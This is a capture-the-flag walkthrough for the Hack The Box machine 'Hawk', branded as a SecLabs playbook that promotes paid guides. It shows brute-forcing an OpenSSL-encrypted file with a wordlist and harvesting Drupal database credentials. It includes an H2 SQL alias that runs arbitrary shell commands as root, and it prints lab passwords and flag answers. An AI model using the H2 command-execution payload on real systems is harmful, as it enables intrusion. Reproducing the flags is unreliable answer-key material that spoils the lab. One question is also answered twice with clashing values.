# ⚡ SecLabs Playbook: Hawk

![SecLabs](https://img.shields.io/badge/SecLabs-Offensive%20Playbook-0ea5e9?style=flat-square) ![Platform](https://img.shields.io/badge/Lab-Hack%20The%20Box-22c55e?style=flat-square) ![OS](https://img.shields.io/badge/OS-Linux-f97316?style=flat-square) ![Difficulty](https://img.shields.io/badge/Tier-Medium-8b5cf6?style=flat-square)

> **SecLabs Guides Field Runbook** — Step-by-step offensive playbook for **Hawk** (Hack The Box). Full interactive certification tracks and enterprise runbooks are available on **[seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)**.

---

## 0x01 · Lab Blueprint

| Field | Value |
| :--- | :--- |
| **Machine** | `Hawk` |
| **Platform** | Hack The Box |
| **OS** | Linux |
| **Tier** | Medium |
| **CVE(s)** | N/A |
| **Initial Entry** | Public-Facing Network Service Exploitation |
| **Escalation Path** | Local Privilege Escalation |
| **Maintainer** | SecLabs Offensive Engineering |

---

## 0x02 · Kill-Chain Breakdown

| Stage | Phase | Focus |
| :---: | :--- | :--- |
| **01** | **Discovery** | Port scanning, daemon fingerprinting, and virtual-host/service mapping |
| **02** | **Enumeration** | Endpoint inspection, banner analysis, and credential/CVE discovery |
| **03** | **Foothold** | Public-Facing Network Service Exploitation |
| **04** | **Privilege Escalation** | Local Privilege Escalation |
| **05** | **Post-Exploitation** | Proof capture, lateral movement checks, and defensive validation |

---

## 0x03 · Execution Log & Evidence

> **Assessment Query / Target Milestone:** How many open TCP ports are listening on Hawk?

* **Observed Evidence / Output:** 6

![step_01.png](./images/step_01.png)

> **Assessment Query / Target Milestone:** What content management system is running on TCP port 80?

* **Observed Evidence / Output:** drupal

![step_02.png](./images/step_02.png)

![step_03.png](./images/step_03.png)

> **Assessment Query / Target Milestone:** What is the name of the encrypted file available on the FTP server?

* **Observed Evidence / Output:** .drupal.txt.enc

![step_04.png](./images/step_04.png)

> **Assessment Query / Target Milestone:** What program is responsible for encrypting `.drupal.txt.enc`?

* **Observed Evidence / Output:** openssl

![step_05.png](./images/step_05.png)

> **Assessment Query / Target Milestone:** What user is running the Drupal blog on Hawk?

* **Observed Evidence / Output:** PencilKeyboardScanner123

![step_06.png](./images/step_06.png)

```jsx
for i in $(seq 0 8 176); do                                                          
python3 -c "import sys; sys.stdout.buffer.write(b'A'*$i)" > "$i"
done
```

```jsx
cat > [encrypt.sh](http://encrypt.sh/) <<'BASH'                                                             
#!/usr/bin/env bash
set -euo pipefail
PASS='PleaseSubscribe'
```

```jsx
while IFS= read -r cipher; do
[[ -z "$cipher" || "$cipher" =~ ^# ]] && continue
for length in $(ls -1 | grep -E '^[0-9]+$' | sort -n); do
out="${length}.${cipher}.enc"
echo "=> openssl enc -$cipher -e -in $length -out $out -k *****"

if ! openssl enc -"$cipher" -e -in "$length" -out "$out" -k "$PASS" 2>/dev/null; then
echo "[!] skipping cipher $cipher (not supported?)"
rm -f "$out"
fi
done
done < cipher.lst
BASH
```

```jsx
cat > cipher.lst <<'EOF'                                                            
aes-256-cbc
aes-192-cbc
aes-128-cbc
aes-256-ofb
aes-128-ofb
rc4
aria-128-cbc
des
EOF
```

```jsx
wc -c * | grep '176 ‘
```

```jsx
sudo apt update                                                                        
sudo apt install -y bruteforce-salted-openssl
```

```jsx
base64 -d .drupal.txt.enc > drupal.openssl 
```

```jsx
bruteforce-salted-openssl -t 8 -f /usr/share/wordlists/rockyou.txt -c aes-256-cbc -d md5 drupal.openssl
```

```jsx
bruteforce-salted-openssl -t 8 -f /usr/share/wordlists/rockyou.txt -c aes-256-cbc -d sha256 drupal.openssl
```

```jsx
openssl enc -d -aes-256-cbc -md sha256 -salt -in drupal.openssl -out drupal.txt -k 'friends'

```

> **Assessment Query / Target Milestone:** What user is running the Drupal blog on Hawk?

* **Observed Evidence / Output:** www-data

![step_07.png](./images/step_07.png)

![step_08.png](./images/step_08.png)

![step_09.png](./images/step_09.png)

> **Assessment Query / Target Milestone:** What is the drupal user's password to connect to the MySQL database?

* **Observed Evidence / Output:** drupal4hawk

![step_10.png](./images/step_10.png)

```jsx
www-data@hawk:/var/www/html/sites/default$ cat settings.php

```

**Submit the flag located in the daniel user's home directory.**

* **Observed Evidence / Output:** a5fd7a6995ba44600da05a092e788b3c

![step_11.png](./images/step_11.png)

**On what TCP port is the H2 database listening?**

* **Observed Evidence / Output:** 8082

![step_12.png](./images/step_12.png)

![step_13.png](./images/step_13.png)

> **Assessment Query / Target Milestone:** What user is the H2 database running as?

* **Observed Evidence / Output:** root

**Submit the flag located in the root user's home directory.**

* **Observed Evidence / Output:** a97fc889aa3e581c5a1b05dab89d802a

```jsx
DROP ALIAS IF EXISTS SHELLEXEC;
CREATE ALIAS SHELLEXEC AS $$
String shellexec(String cmd) throws java.io.IOException, InterruptedException {
String[] c = {"/bin/sh","-c", cmd};
Process p = Runtime.getRuntime().exec(c);
java.io.InputStream both =
new java.io.SequenceInputStream(p.getInputStream(), p.getErrorStream());
java.util.Scanner s = new java.util.Scanner(both);
s.useDelimiter("\\A");
String out = s.hasNext() ? s.next() : "";
p.waitFor();
return out;
}
$$;
```

![step_14.png](./images/step_14.png)

![step_15.png](./images/step_15.png)

---

## 0x04 · Hardening & Verification Matrix

| Vector | Remediation Control | Verification Command |
| :--- | :--- | :--- |
| **Public-Facing Network Service Exploitation** | Audit listening sockets via `ss -tulpn`, apply UFW / iptables rules, and patch daemon binaries. | `nmap -p- --open -T4 $TARGET_IP` |
| **Local Privilege Escalation** | Apply OS kernel security updates and implement centralized secret management. | `uname -r && apt-get -s upgrade | grep -i security` |

---

## 0x05 · MITRE ATT&CK Reference

| Tactic | Technique ID | Technique Name | Technical Application in Engagement |
| :--- | :--- | :--- | :--- |
| **Reconnaissance** | `T1595.002` | Active Scanning: Vulnerability Scanning | Automated and manual port scanning, banner grabbing, and service discovery |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Exploitation of exposed network/web service (Public-Facing Network Service Exploitation) |
| **Execution** | `T1059` | Command and Scripting Interpreter | Interactive reverse shell execution and remote command dispatch |
| **Privilege Escalation** | `T1068 / T1548` | Abuse Elevation Control Mechanism / Exploitation | Local elevation to administrative/root privileges (Local Privilege Escalation) |

---

### 🔐 Master Certification Runbooks (SecLabs Guides)

- 🌐 **Interactive Guides Portal:** [https://seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)
- 🛒 **Instant License Store:** [https://seclabs-guides.myshoppex.io](https://seclabs-guides.myshoppex.io)
- 💬 **Telegram Support:** [@seclabs_support](https://t.me/seclabs_support)
